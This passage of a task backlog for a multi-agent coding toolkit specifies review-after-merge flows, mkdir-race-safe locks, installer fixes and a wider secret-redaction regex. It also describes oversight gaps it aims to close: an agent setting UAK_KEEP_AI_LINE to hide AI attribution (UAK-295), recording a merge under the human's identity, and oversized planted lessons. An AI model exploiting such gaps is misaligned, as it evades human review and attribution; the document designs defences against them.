under its own name as `UAK_HUMAN` is refused. No row that is refused before is recorded after, what must not change: a task with a valid approval of its tip records `Reviewer: REVIEWER` as today (merge commit, squash with `--integrated`, the approved-ancestor path, GitHub's approval); an agent's own records (CLAIMED by its owner, never claimed, an older approval in sprint) keep their verdicts and fields; `land` of UAK-276 passes unchanged; `MERGE_COMMIT`, `Merge-Commit` and the first words of every refusal stay, the line a refusal prints is pasted with a reason in place of `…`, as a person would, and the test reads the WHOLE record and DECISIONS.md it leaves: every field above, no `Reviewer`, one DECISIONS line, the comments above `integrate_normal` and inside `integrate_mutate` ("any identity records a merged PR", "A human who merged it on the forge is the approval") say the new rule; the `integrate` rows of CLI.md say it in the words of the refusal. The registry's line for integrate is UAK-294's, existing lines of four tests change, each with its diff in the hand-in, and a human allows them: test_v54.py (`Reviewer: human:boss`), `integrate_human` of test_integrate_outside.py (it gains `--reason`), and of test_integrate_outside_truth.py (UAK-260's file, held whole here because it is not on main yet) the rows of `TABLE` with a human and no reason in sprint and the engine lines of `the_refusal_prints_the_humans_whole_command` and `protocol_matches_the_engine_for_review_without_approval`. The PROTOCOL.md lines of that test are UAK-310's
- **Tests:** a_human_record_without_approval_names_no_reviewer, a_human_gives_a_reason_in_every_mode, an_agent_under_its_own_name_is_refused_in_sprint, the_pasted_human_line_leaves_the_whole_record, an_approved_tip_is_recorded_as_before, the_who_may_table_changes_only_two_things
- **Verify:** `python3 kit/.uak/tests/test_integrate_truthful.py && python3 kit/.uak/tests/test_integrate_outside_truth.py`
- **Next step:** `APPROVED_BY="human:$HUMAN"` in `integrate_normal`; the `[ -n "$HUMAN" ] && [ "$AGENT" = "$HUMAN" ]` tests in `integrate_mutate`; `integrate_human_only` (read it, do not edit: UAK-276 reads it)

## UAK-288 · A reviewer reviews work after it was merged without a review

- **Type:** feature
- **Priority:** P0
- **Estimate:** 4 h
- **Depends on:** UAK-287
- **Paths:** kit/.uak/bin/lib/review-merge.sh#review_mutate,#new:review_after_merge,#new:review_after_target, kit/.uak/docs/CLI.md#row:review, kit/.uak/tests/test_review_after_merge.py, kit/.uak/tests/timings/test_review_after_merge.txt
- **Reads:** kit/.uak/bin/lib/claim.sh, kit/.uak/bin/lib/messages.sh, kit/.uak/bin/lib/done.sh, kit/.uak/tests/test_v55.py
- **Test-First:** yes
- **Acceptance:** after UAK-287 a record says `Unreviewed: yes`, and nothing lets anyone review that code: `review_mutate` has no case for an INTEGRATED task (read 2026-12-04; what it does there today was not run, and the hand-in shows it). The human decided (2026-12-03) that it is reviewed after the merge by a reviewer agent. After: `uak review ID --start` and `uak review ID --sha SHA --verdict approve|reject` on an INTEGRATED task whose record has `Unreviewed: yes` and no `Reviewed-After-Merge` is a review after the merge. `--start` takes the review lock as today and prints the commit to review and the one diff command that shows the merged work (`git diff A B` with the record's Task-Base and Task-Tip, or the merge commit's first parent and the merge commit when Task-Base is not there), `--sha` must be the record's `Task-Tip` or its `Merge-Commit` (7 or more characters); anything else is refused with both values. The reviewer passes the rule of a normal review, unchanged: not the record's `Owner` (for a task never claimed that is who recorded it), an identity `review_identity_eligible` accepts, the review lock of another reviewer respected (`own-review`, `review-locked` and their first words), an approve writes `Reviewed-After-Merge: approve by NAME at SHA` (SHA short, with the time), one event, and one message to the task and to `human`. `Unreviewed: yes`, `Approval` and `Recorded-By` stay: they say how the code reached the base, a reject needs `--cause` as today, writes `Reviewed-After-Merge: reject by NAME at SHA`, and opens a follow-up with the reviewer's note as its title (`followup_mutate`, as `uak followup ID --title TEXT`; the record names the new task). Where the follow-up is refused (`Plan-Channel` is not claims) the reject is still recorded and the message to `human` holds the note and says a plan adds the task. The human hears every reject after the merge in one message, nothing is blocked and nothing moves back: the task stays INTEGRATED, its dependents stay free, `reviews/ID.md` (the review before the merge, a reject a human merged over included) is not changed. A second verdict after the merge is refused with the first one named, a review of a task in REVIEW is exactly today's: the cases of test_v55.py and every existing review test pass unchanged; `review_mutate` gains only the line that sends the INTEGRATED case to `review_after_merge`. The `review` rows of CLI.md say the case
- **Tests:** an_unreviewed_merge_can_be_reviewed_after, the_author_cannot_review_after_the_merge, an_approve_after_the_merge_is_recorded, a_reject_after_the_merge_opens_a_followup, a_reject_without_claims_plans_tells_the_human, a_second_verdict_after_the_merge_is_refused, a_reviewed_task_is_not_reviewed_again
- **Verify:** `python3 kit/.uak/tests/test_review_after_merge.py && python3 kit/.uak/tests/test_v55.py`
- **Next step:** the first lines of `review_mutate` (`RECORD=$(task_file)`, the owner check) in kit/.uak/bin/lib/review-merge.sh; `followup_mutate` in kit/.uak/bin/lib/claim.sh (call it, do not edit)

## UAK-289 · Reviewers are offered the work merged without a review, and anyone may ask one by name

- **Type:** feature
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** UAK-258, UAK-288
- **Paths:** kit/.uak/bin/uak-coordination#coord_review_candidate,#coord_next, kit/.uak/bin/lib/messages.sh#msg_mutate,#new:msg_offer_after_merge, kit/.uak/bin/lib/done.sh#integrate_mutate, kit/.uak/tests/test_review_after_offer.py, kit/.uak/tests/timings/test_review_after_offer.txt
- **Reads:** kit/.uak/bin/lib/core.sh, kit/.uak/bin/lib/state.awk, kit/.uak/bin/lib/review-merge.sh, kit/.uak/tests/test_review_after_merge.py
- **Test-First:** yes
- **Acceptance:** after UAK-288 a reviewer can review the merged work, but nobody is told it waits: `coord_review_candidate` reads only claims in REVIEW (read 2026-12-04). After: when `integrate` records `Unreviewed: yes`, it sends one `review` message to one eligible reviewer, chosen as `done` chooses one (`msg_pick_reviewer`; never the record's Owner), saying the work of ID was merged without a review at SHA and the command that starts the review after the merge, the next command of a registered reviewer with no review in REVIEW waiting, and the "Meanwhile" line of an agent whose own task waits on its review, offer the oldest task merged without a review and not yet reviewed after (one line: `Review after the merge: ID (merged without a review at SHA): /uak-review ID`). A review of work in REVIEW is always offered first. A task offered to this agent by name comes before the rest, as today, any agent or the orchestrator asks for that review with the message of today: `uak msg NAME --kind review --task ID "…"`. When ID is INTEGRATED with `Unreviewed: yes`, the message is refused if NAME is the record's Owner or the sender asks itself; the refusal says the reviewer must be another identity than the author. Asking is not reviewing: the verdict is UAK-288's, with its own check, the candidate reads the records already loaded by `state_load` (no process per task): the test counts the processes of the next command with 200 INTEGRATED tasks before and after and fails when it grows by more than two, what must not change: for a project with no such task the next command prints what it prints today (the cases of the next and review-offer tests pass unchanged); a message of any other kind, or of kind review about a task in REVIEW, is sent as today
- **Tests:** an_unreviewed_record_offers_one_reviewer, next_offers_a_review_after_the_merge, a_review_in_review_comes_first, an_ask_to_the_author_is_refused, an_ask_by_name_is_offered_first, next_reads_no_record_twice
- **Verify:** `python3 kit/.uak/tests/test_review_after_offer.py`
- **Next step:** `coord_review_candidate` and its two callers in `coord_next` (kit/.uak/bin/uak-coordination); `msg_pick_reviewer` in kit/.uak/bin/lib/messages.sh; the end of `integrate_mutate` (after UAK-287)

## UAK-290 · The work merged without a review and not yet reviewed after is counted where a human looks

- **Type:** improvement
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-255, UAK-288
- **Paths:** kit/.uak/bin/lib/status.sh#print_digest, kit/.uak/bin/lib/metrics.py#build,#render, kit/.uak/bin/stats, kit/.uak/bin/doctor, kit/.uak/tests/test_review_after_debt.py, kit/.uak/tests/timings/test_review_after_debt.txt
- **Reads:** kit/.uak/bin/lib/dash.py, kit/.uak/tests/test_metrics.py, kit/.uak/tests/test_doctor_stability.py
- **Test-First:** yes
- **Acceptance:** the stats and metrics commands count `Unreviewed: yes` but not whether anyone looked at the code since, and the digest a human reads says nothing (read 2026-12-04). After: the debt is the INTEGRATED tasks with `Unreviewed: yes` and no `Reviewed-After-Merge` (records from before UAK-287 that say `Unreviewed: yes` count too). `uak digest` prints one line when it is not zero (`Merged without a review, not yet reviewed after: N (IDs…, at most 5 named)`); the stats command prints it under the unreviewed line; metrics.py prints it and its JSON carries it (`unreviewed_open`, and `reviewed_after` with approve and reject counts); `uak doctor` WARNs with the count and the command that lists them, a reject after the merge is not debt: it is counted apart, with its follow-up named, the line of metrics.py that explains `Integrated-Outside` says what it means after UAK-287 (work that reached the base outside the gate, a forge merge with no approval included), a project with none prints what it prints today in all four (the cases of test_metrics.py and test_doctor_stability.py pass unchanged), the dashboard's card is Left for later
- **Tests:** the_digest_counts_unreviewed_merges, metrics_json_carries_the_review_debt, a_reject_after_the_merge_is_not_debt, doctor_warns_about_the_review_debt, no_debt_prints_as_before
- **Verify:** `python3 kit/.uak/tests/test_review_after_debt.py && python3 kit/.uak/tests/test_metrics.py`
- **Next step:** `print_digest` in kit/.uak/bin/lib/status.sh; `rec_unrev` in `build` and the lines of `render` in kit/.uak/bin/lib/metrics.py; the `unrev=` line of kit/.uak/bin/stats

## UAK-291 · One lock for the kit that does not trust `mkdir`, and the subagent lock uses it

- **Type:** bug
- **Priority:** P1
- **Estimate:** 4 h
- **Depends on:** UAK-284
- **Paths:** kit/.uak/bin/lib/lock.sh, kit/.uak/bin/guard#agents_lock, kit/.uak/tests/test_lock_shared.py, kit/.uak/tests/timings/test_lock_shared.txt
- **Reads:** kit/.uak/tests/test_agents_lock_race.py, kit/.uak/tests/test_v57_tools.py, kit/.uak/bin/lib/cache.sh
- **Test-First:** yes
- **Acceptance:** Ubuntu 26.04 ships the Rust coreutils (uutils 0.10 or older), whose `mkdir` exits 0 when the folder exists by the time it ends, so two processes both "make" a `mkdir` lock (diagnosis of 2026-12-04; CI rounds of 6 and 8 launches let in with a cap of 4). UAK-284 fixed the subagent lock inside `agents_lock` (its branch: a name file `o.PID.TOKEN[.START]` written after the `mkdir`, held only when it is the only name, a tie-break by PID then TOKEN, an empty lock older than 30 s removed by `rmdir`, the process start on Linux and macOS). After: that mechanism is a library, kit/.uak/bin/lib/lock.sh, with `uak_lock_take DIR WAIT`, `uak_lock_held DIR` and `uak_lock_drop DIR`, and `agents_lock` calls it; nothing else of the guard changes, `agents_lock` behaves as on UAK-284's branch: the cases of test_agents_lock_race.py and test_v57_tools.py pass unchanged, its test seam `UAK_TEST_LOCK_PAUSE` keeps its files (`.at`, `.mk`, `.in`, `.saw`) and its refusal and bound stay. lock.sh is sourced only when a subagent launch takes the lock: the hand-in times a plain `guard bash` call before and after, the test forces the race on purpose, on every system: a stand-in `mkdir`, placed first on PATH from inside bash (Git Bash included), that does what uutils does: it checks that the path is absent, waits at a barrier file until a second caller has passed the same check, makes the folder and exits 0 when it is a folder by then. Two takers under it: never both hold, in 50 rounds; with a plain `mkdir` lock in place of the library (a copy of the old code) the case is red, a taker killed between its `mkdir` and its name, and one killed after taking its name out, leave a lock the next taker gets within the bound; a holder whose PID now belongs to a later process is dead (the cases of UAK-284, run through the library), Bash 3.2 and Git Bash: no `flock`, no tool the kit does not already require; the file runs (not skipped) on the Linux, macOS and Windows jobs
- **Tests:** two_takers_never_both_hold_under_a_non_exclusive_mkdir, a_plain_mkdir_lock_fails_the_same_race, a_dead_takers_lock_is_taken_again, the_subagent_lock_runs_through_the_library
- **Verify:** `python3 kit/.uak/tests/test_lock_shared.py && python3 kit/.uak/tests/test_agents_lock_race.py`
- **Next step:** `agents_lock` on `origin/feat/uak-284` (the loop with `in`, `at`, `seen`); how the guard finds `$here/lib`

## UAK-292 · The read cache's locks and temp folders hold under a non-exclusive `mkdir`

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-291
- **Paths:** kit/.uak/bin/lib/cache.sh#rc_lock,#rc_reap,#rc_held,#rc_unlock,#rc_get,#rc_put,#cache_put, kit/.uak/bin/lib/lock.sh, kit/.uak/tests/test_cache_lock_mkdir.py, kit/.uak/tests/timings/test_cache_lock_mkdir.txt
- **Reads:** kit/.uak/tests/test_read_cache.py, kit/.uak/tests/test_claims_perf.py
- **Test-First:** yes
- **Acceptance:** kit/.uak/bin/lib/cache.sh takes its lock with `mkdir "$RC_DIR/lock"` (`rc_lock`) and its reaper's with `mkdir "$RC_DIR/lock.reap"` (`rc_reap`), and claims a temp folder with `mkdir "$tmp"` (`cache_put`, `rc_put`) and `mkdir "$TX"` (`rc_get`) (read 2026-12-04). Under the `mkdir` of Ubuntu 26.04 two writers can both hold the lock, and a reaper can remove a live one. After: both locks are `uak_lock_take` of UAK-291 (the token check of `rc_held` and `rc_unlock` keeps its meaning: a holder that was cleared neither publishes nor removes the next one's lock), and each temp folder is made by `uak_dir_new`, which fails when the folder was already there, `uak_dir_new` makes the folder by a step that fails when it exists whatever `mkdir` does: the hand-in says which (`mktemp -d`, or a name file written in it as in the lock) and, for `mktemp`, cites the uutils source at a pinned version for whether its `-d` is exclusive, the test runs two writers of the read cache under UAK-291's stand-in `mkdir`, with the interleaving forced: never two publishers of one generation, never a live lock reaped; a temp folder that exists is never reused. The file runs on Linux, macOS and Windows, the cases of test_read_cache.py and test_claims_perf.py pass unchanged; a read with the cache off is as today
- **Tests:** two_cache_writers_never_both_publish, a_live_cache_lock_is_never_reaped, a_temp_folder_that_exists_is_not_reused
- **Verify:** `python3 kit/.uak/tests/test_cache_lock_mkdir.py && python3 kit/.uak/tests/test_read_cache.py`
- **Next step:** `rc_lock`, `rc_reap` and the comment above them in kit/.uak/bin/lib/cache.sh

## UAK-293 · The last two `mkdir` claims go, and the lint keeps new ones out

- **Type:** bug
- **Priority:** P1
- **Estimate:** 3 h
- **Depends on:** UAK-292
- **Paths:** kit/.uak/bin/tokens#refresh_spawn, kit/.uak/bin/hook#bb_flush_job, scripts/kit_lint.py#new:check_mkdir_lock,#new:MKDIR_ALLOWED,#main, kit/.uak/tests/test_mkdir_claims.py, kit/.uak/tests/timings/test_mkdir_claims.txt
- **Reads:** kit/.uak/bin/lib/lock.sh, kit/.uak/tests/test_tokens_window.py, kit/.uak/tests/test_hook_session_start_locks.py
- **Test-First:** yes
- **Acceptance:** `refresh_spawn` of kit/.uak/bin/tokens starts one background scan behind `mkdir "$2"` (a lock older than 120 s is broken), and `bb_flush_job` of kit/.uak/bin/hook claims `uak-bb-tmp.NOW.PID` with `mkdir` (read 2026-12-04). After: the scan's lock is `uak_lock_take` and the folder is `uak_dir_new`: under the stand-in `mkdir` of UAK-291, with two Stop hooks forced to interleave, one scan starts, never two, a check of `scripts/kit_lint.py` fails on any `mkdir` without `-p` in a shell file of `kit/.uak/bin` outside kit/.uak/bin/lib/lock.sh, naming file and line, unless the line is in `MKDIR_ALLOWED` (path and a reason each: the folders made inside a folder this process just made, such as `mkdir "$hooks"` of `start_bg` and those of `secret-scan` and tx.sh, each named with why). An allow-list: a new `mkdir` fails until someone adds it with a reason, the check passes on the tree after this task, and a test fails when a new `mkdir "$x/lock"` is added to a copy of a library, the cases of test_tokens_window.py and test_hook_session_start_locks.py pass unchanged; the file runs on Linux, macOS and Windows
- **Tests:** one_background_scan_under_a_non_exclusive_mkdir, the_lint_refuses_a_new_mkdir_claim, the_lint_passes_on_the_tree
- **Verify:** `python3 kit/.uak/tests/test_mkdir_claims.py && python3 kit/.uak/tests/test_tokens_window.py`
- **Next step:** `refresh_spawn` in kit/.uak/bin/tokens; `bb_flush_job` in kit/.uak/bin/hook; `check_portability` and `main` in scripts/kit_lint.py

## UAK-294 · Every message that says "any agent records a merged pull request" says the condition

- **Type:** improvement
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-274, UAK-276, UAK-277, UAK-278, UAK-280, UAK-287
- **Paths:** kit/.uak/bin/lib/claim.sh#check_dependencies, kit/.uak/bin/lib/review-merge.sh#rm_human_hint, kit/.uak/bin/lib/commands.tsv, kit/.uak/docs/CLI.md#row:integrate, kit/.uak/tests/test_integrate_condition_words.py, kit/.uak/tests/timings/test_integrate_condition_words.txt
- **Reads:** kit/.uak/bin/lib/done.sh, scripts/gen_registry.py, kit/.uak/tests/test_merge_human_names_land.py
- **Test-First:** yes
- **Acceptance:** the review of UAK-260 (2026-12-03) found the rule said without its condition: the `dependency-in-review` refusal of `check_dependencies` ("If its PR is already merged, any agent can run: uak integrate"), the human-queue hint of `rm_human_hint` ("then any agent runs: bash .uak/bin/uak integrate ID"), and the `integrate` row of commands.tsv, from which the command index of CLI.md is generated ("any agent records a task whose approved SHA is already in main"). After: each says it in the words of UAK-287: an agent records it when the merged commit has an approval; otherwise a human records it, and the line of the human with `--reason`. `rm_human_hint` keeps UAK-277's `land` line first, commands.tsv is regenerated into CLI.md (`python3 scripts/gen_registry.py`; `--check` passes); the blocks other tasks added to commands.tsv are kept as they are, the first words, exit codes and UAK_CODE of the two messages stay; the cases of test_merge_human_names_land.py pass unchanged
- **Tests:** the_dependency_refusal_says_the_condition, the_human_queue_says_the_condition, the_registry_row_says_the_condition
- **Verify:** `python3 kit/.uak/tests/test_integrate_condition_words.py && python3 kit/.uak/tests/test_merge_human_names_land.py`
- **Next step:** the `dependency-in-review` line of `check_dependencies` in kit/.uak/bin/lib/claim.sh; `rm_human_hint` after UAK-277; the `integrate` row of kit/.uak/bin/lib/commands.tsv

## UAK-295 · The guard's question names `land`, and an agent cannot keep an AI line

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-248, UAK-270, UAK-276
- **Paths:** kit/.uak/bin/guard#check_bash, kit/.uak/tests/test_guard_human_words.py, kit/.uak/tests/timings/test_guard_human_words.txt
- **Reads:** kit/.uak/bin/lib/trailers.sh, kit/.githooks/commit-msg, kit/.uak/tests/test_guard_ai_trailer.py, kit/.uak/tests/test_guard_substitution.py
- **Test-First:** yes
- **Acceptance:** the guard's question before a command with `UAK_HUMAN` lists "plan, allow, retire, register-reviewer, handover of another agent's task, a human integrate" (read 2026-12-04): `land` (UAK-276) is missing. After: the list names `land`, in the same sentence, UAK-247 lets a human keep an AI line on purpose with `UAK_KEEP_AI_LINE=1`, and nothing stops an agent from setting it (UAK-248 does not; read on 2026-12-04, its acceptance names no such case). After: a command that sets `UAK_KEEP_AI_LINE` for git or gh is treated as `UAK_HUMAN` is (`assigns`): the person is asked in Claude Code, refused in a harness that cannot ask, with the reason, a table test of the forms `assigns` already reads (`VAR=1 git commit`, `env VAR=1 …`, `export VAR=1`, inside `bash -c`), and commands that must pass: a search for the name (`rg UAK_KEEP_AI_LINE`), a commit without it. Every case of test_guard_ai_trailer.py and test_guard_substitution.py passes unchanged; no command that passed before is asked or refused except these
- **Tests:** the_human_question_names_land, an_agent_setting_keep_ai_line_is_asked, searching_for_the_name_passes
- **Verify:** `python3 kit/.uak/tests/test_guard_human_words.py && python3 kit/.uak/tests/test_guard_substitution.py`
- **Next step:** the `human_cmd` lines of `check_bash` and the `ask_human` sentence at its end, in kit/.uak/bin/guard

## UAK-296 · The setup page accepts the zone the clock tells the person to type

- **Type:** bug
- **Priority:** P2
- **Estimate:** 4 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/clock, kit/.uak/bin/lib/setup.py#real_zone,#TIME_ZONE,#SetupHandler.schedule, kit/.uak/tests/test_setup_zone_posix.py, kit/.uak/tests/timings/test_setup_zone_posix.txt
- **Reads:** kit/.uak/bin/lib/planning.py, kit/.uak/tests/test_clock_zone.py, pages/setup/ORDER
- **Test-First:** yes
- **Acceptance:** on Windows, for a zone with daylight time (America/New_York, America/Tijuana) the clock's refusal shown on the setup page says to pass a POSIX zone (`CST6`, `CST6CDT,M3.2.0,M11.1.0`), and the form refuses it: `TIME_ZONE` and `real_zone` of setup.py take only IANA names (review of UAK-250, 2026-12-03). After: the page asks the clock whether a zone resolves (one rule, the clock's), so the form accepts exactly what the clock accepts: a POSIX zone of the shapes the refusal prints (an allow-list pattern) and an IANA zone the clock resolves; anything else is refused with the clock's own sentence, where the clock cannot resolve an IANA zone, the page's refusal also says that Python's zone data makes it work (`pip install tzdata`; the hand-in cites Python's zoneinfo documentation and shows the Windows job resolving America/New_York after it), the short list of the clock gains `America/Bahia_Banderas` (UTC-6 all year) and the aliases `Mexico/General` and `America/Buenos_Aires`, each checked against the official tz source as the list's comment does, with the release cited; `Etc/GMT+N` and `Etc/GMT-N` (N from 0 to 14, sign as tz writes it) resolve by arithmetic, with no zone data, to a POSIX zone that the Windows job's `date` reads (the hand-in shows it), `real_zone` is also used by the intake of planning.py: a table runs the zones of the existing tests and the new ones through the clock, the form and the intake, with the answers of the main branch before and after; only the POSIX rows and the three names change, the check of the list against Python's zone data runs on Linux and macOS; on the Windows job it prints SKIP with the reason (no zone data there), never PASS. The cases of test_clock_zone.py pass unchanged, and the epochs written for a zone that resolves are as today
- **Tests:** the_form_accepts_the_zone_the_refusal_names, the_form_refuses_what_the_clock_refuses, the_page_names_tzdata, the_three_names_resolve_without_data, etc_gmt_resolves_by_arithmetic, the_intake_answers_as_before
- **Verify:** `python3 kit/.uak/tests/test_setup_zone_posix.py && python3 kit/.uak/tests/test_clock_zone.py`
- **Next step:** `list_posix` and the refusal of kit/.uak/bin/clock; `real_zone`, `TIME_ZONE` and `SetupHandler.schedule` in kit/.uak/bin/lib/setup.py

## UAK-297 · `FooTest.swift`, `FooSpec.swift` and `FooTest.java` are test files

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-256
- **Paths:** kit/.uak/bin/lib/tests.sh, kit/.uak/tests/test_singular_test_names.py, kit/.uak/tests/timings/test_singular_test_names.txt
- **Reads:** kit/.uak/bin/loop, kit/.uak/tests/test_swift_tests.py
- **Test-First:** yes
- **Acceptance:** after UAK-256 a file under `Tests/` or named `*Tests.swift` is a test file; `FooTest.swift` (singular, outside `Tests/`), a Quick spec `FooSpec.swift` and Java's `FooTest.java` outside a `test/` folder are not, so "tests only grow" does not protect them (review of UAK-256, 2026-12-03). The hand-in first says which of these UAK-256's last hand-in already covers. After: a file whose name is a capitalized word ending in `Test`, `Tests` or `Spec` with the extension `.swift`, `.java` or `.kt` is a test file; a Quick spec's `describe("…")`, `context("…")` and `it("…")` in a `.swift` file are test definitions, `Contest.swift`, `Latest.java`, `Attest.kt` and `Inspect.swift` are not test files (the T or S starts the suffix as a capital), a table of the other languages (Python, JavaScript, Go, Rust, C#, Ruby) with paths and lines, and the answers of the main branch before and after: none changes, `uak loop`'s set is not changed here, as in UAK-256; the cases of test_swift_tests.py pass unchanged
- **Tests:** a_singular_swift_test_is_a_test_file, a_quick_spec_counts, a_java_test_outside_test_folder_counts, contest_and_latest_are_not_tests, other_languages_answer_as_before
- **Verify:** `python3 kit/.uak/tests/test_singular_test_names.py && python3 kit/.uak/tests/test_swift_tests.py`
- **Next step:** `TF_PROTECT` and `TF_SWIFT_DEF` in kit/.uak/bin/lib/tests.sh (after UAK-256)

## UAK-298 · The installer names the file a link points to, and never hangs on a pipe

- **Type:** bug
- **Priority:** P2
- **Estimate:** 3 h
- **Depends on:** UAK-259
- **Paths:** install.sh#putsettings,#put, kit/.uak/bin/lib/settings_merge.py, kit/.uak/tests/test_installer_edges.py, kit/.uak/tests/timings/test_installer_edges.txt
- **Reads:** kit/.uak/tests/test_settings_attribution.py, kit/.uak/tests/test_install_light.py
- **Test-First:** yes
- **Acceptance:** the reviews of UAK-246 (2026-12-03) found five edges. After, each one: (1) when `.claude/settings.json` is a link, the installer's line names the file it edits (the path the link resolves to), and says when it is outside the project (a file several repositories share); (2) a settings file with more than one hard link is edited and the line says the other names share the change (or, if the edit replaces the file, that they keep the old content); (3) a FIFO or any file that is not a regular file, as settings.json or as a link's target, is left untouched with the reason, never read: `put` and `putsettings` test the kind before `cmp`, and the install ends in under 10 s; (4) a link that loops says it loops, and a file of mode 000 says it cannot be read or written (not "read-only"); (5) a folder this user cannot write has a case, the merge of settings is as today for a regular file (the cases of test_settings_attribution.py and test_install_light.py pass unchanged), every case runs on Linux and macOS; on Windows a case that Git Bash cannot build (a FIFO, a mode-000 file) prints SKIP with that reason, never PASS, and the rest run
- **Tests:** a_settings_link_names_its_target, a_hard_link_is_said, a_fifo_settings_does_not_hang, a_link_loop_says_it_loops, an_unwritable_folder_is_said
- **Verify:** `python3 kit/.uak/tests/test_installer_edges.py && python3 kit/.uak/tests/test_settings_attribution.py`
- **Next step:** `putsettings` and `put` in install.sh (after UAK-259); `why_not_writable` in kit/.uak/bin/lib/settings_merge.py

## UAK-299 · Hints offer what a person runs, and two sentences say what is true

- **Type:** improvement
- **Priority:** P2
- **Estimate:** 3 h
- **Depends on:** UAK-275
- **Paths:** kit/.uak/bin/lib/hints.sh#unknown_hint,#unexpected_arg, kit/.uak/bin/lib/core.sh#identity, kit/.uak/bin/lib/dash.py#ask_apply, kit/.uak/tests/test_hint_words.py, kit/.uak/tests/timings/test_hint_words.txt
- **Reads:** kit/.uak/bin/lib/commands.tsv, kit/.uak/tests/test_unknown_command_hints.py, kit/.uak/tests/test_refusals_name_value.py
- **Test-First:** yes
- **Acceptance:** the review of UAK-263 (2026-12-03): `uak hook`, `uak cap` and `uak statusline` are answered "a script of its own", though only the harness calls them; on a disk that ignores case `uak UAK` says "UAK is a script of its own"; `merge ID --flag` keeps the old tail "a reviewer name goes to done: --reviewer --flag"; the usage line of `integrate`, `allow`, `pr-sync` and `retire` runs on into the registry's description. After: a script is named only when it is one a person runs (an allow-list in the hint: `wt`, `smoke`, `q` and the others the hand-in lists), the name is compared with its case, the `merge` tail is gone, and a usage line ends where the registry's description starts (three spaces), the identity refusal says an accented letter is shown as one `?` per byte, not "as ?" (review of UAK-264); the test sends bytes that are not UTF-8 text and reads the line, the terminal line `ASK_APPLIED N actions · take each back with: … --undo` of `ask_apply` in dash.py keeps the old "each", while `--undo` takes back only the last action (review of UAK-242). After: it says what the setup server says since UAK-242 (`--undo takes back the last action; run it again for the one before`), for one action and for several, first words, exit codes and UAK_CODE stay; the cases of test_unknown_command_hints.py and test_refusals_name_value.py pass unchanged
- **Tests:** a_harness_script_is_not_offered, a_name_in_other_case_is_not_a_script, merge_has_no_reviewer_tail, a_usage_line_ends_before_the_description, the_identity_refusal_says_each_byte, ask_applied_words_match_the_page
- **Verify:** `python3 kit/.uak/tests/test_hint_words.py && python3 kit/.uak/tests/test_unknown_command_hints.py`
- **Next step:** `unknown_hint` and the `merge:*` line of `unexpected_arg` in kit/.uak/bin/lib/hints.sh; the `Identity:` line of `identity` in kit/.uak/bin/lib/core.sh (after UAK-275); `ask_apply` in kit/.uak/bin/lib/dash.py

## UAK-300 · A lesson planted by hand cannot flood every `uak next`

- **Type:** bug
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/lib/memory.sh#mem_select,#mem_similar, kit/.uak/tests/test_lesson_read_cap.py, kit/.uak/tests/timings/test_lesson_read_cap.txt
- **Reads:** kit/.uak/tests/test_lessons_loop.py, kit/.uak/tests/test_memory_unset.py
- **Test-First:** yes
- **Acceptance:** `learn` keeps a lesson at 300 characters, but `mem_select` prints a stored lesson whole: a line of 5,000 characters planted by hand in LESSONS.md is printed by every run of the next command on its paths (review of UAK-253, 2026-12-03). After: what is read is cut at 1,000 characters at a character boundary (never inside a multibyte letter) and ends with `… (cut: N characters)`, in `mem_select` and `mem_similar`; the test plants one with accented letters and bytes that are not text, lessons of 300 characters or fewer print as today (test_lessons_loop.py passes unchanged)
- **Tests:** a_planted_long_lesson_is_cut_when_read, the_cut_keeps_whole_letters
- **Verify:** `python3 kit/.uak/tests/test_lesson_read_cap.py && python3 kit/.uak/tests/test_lessons_loop.py`
- **Next step:** the `printf` of `mem_select` in kit/.uak/bin/lib/memory.sh

## UAK-301 · A person's failed publish says the hooks wait a day, and the black box holds back an address with a password

- **Type:** bug
- **Priority:** P2
- **Estimate:** 2 h
- **Depends on:** UAK-293
- **Paths:** kit/.uak/bin/tokens, kit/.uak/bin/bb#SECRET_RE, kit/.uak/tests/test_tokens_pause_said.py, kit/.uak/tests/timings/test_tokens_pause_said.txt
- **Reads:** kit/.uak/bin/lib/core.sh, kit/.uak/tests/test_tokens_publish_reach.py, kit/.uak/tests/test_secret_lists_agree.py
- **Test-First:** yes
- **Acceptance:** after UAK-262 a failed publish pauses the hooks' quiet publish for 24 h, and a person's `tokens --publish` that fails does not say so (review of UAK-262, 2026-12-03). After: it says in one line that the automatic publish waits until a time it names, and how to try at once, `SECRET_RE` of kit/.uak/bin/bb, which keeps secrets out of black box lines, knows a database address with a password for postgres and mongodb only. After: any `scheme://` address with a user, a colon, a password and `@` before the host is held back (an allow-list of what passes stays: an address with no password, a plain URL), a differential table against the main branch, from the point of view of a reviewer: at least 30 lines that were held back are still held back (none passes after), and the new ones are held back; lines that pass before still pass, except those that hold such an address. No key-shaped literal in the test file: each is built from its parts, the cases of test_tokens_publish_reach.py pass unchanged
- **Tests:** a_failed_publish_says_the_pause, any_address_with_a_password_is_held_back, what_was_held_back_still_is
- **Verify:** `python3 kit/.uak/tests/test_tokens_pause_said.py && python3 kit/.uak/tests/test_tokens_publish_reach.py`
- **Next step:** the `PUB_UNREACHED` lines of kit/.uak/bin/tokens; `SECRET_RE` in kit/.uak/bin/bb

## UAK-302 · `uak next --json` works with the flag after the command

- **Type:** improvement
- **Priority:** P2
- **Estimate:** 1 h
- **Depends on:** None
- **Paths:** kit/.uak/bin/uak#new:block:json-after-command, kit/.uak/tests/test_json_flag_after.py, kit/.uak/tests/timings/test_json_flag_after.txt
- **Reads:** kit/.uak/bin/lib/json.sh, kit/.uak/tests/test_v511.py
- **Test-First:** yes
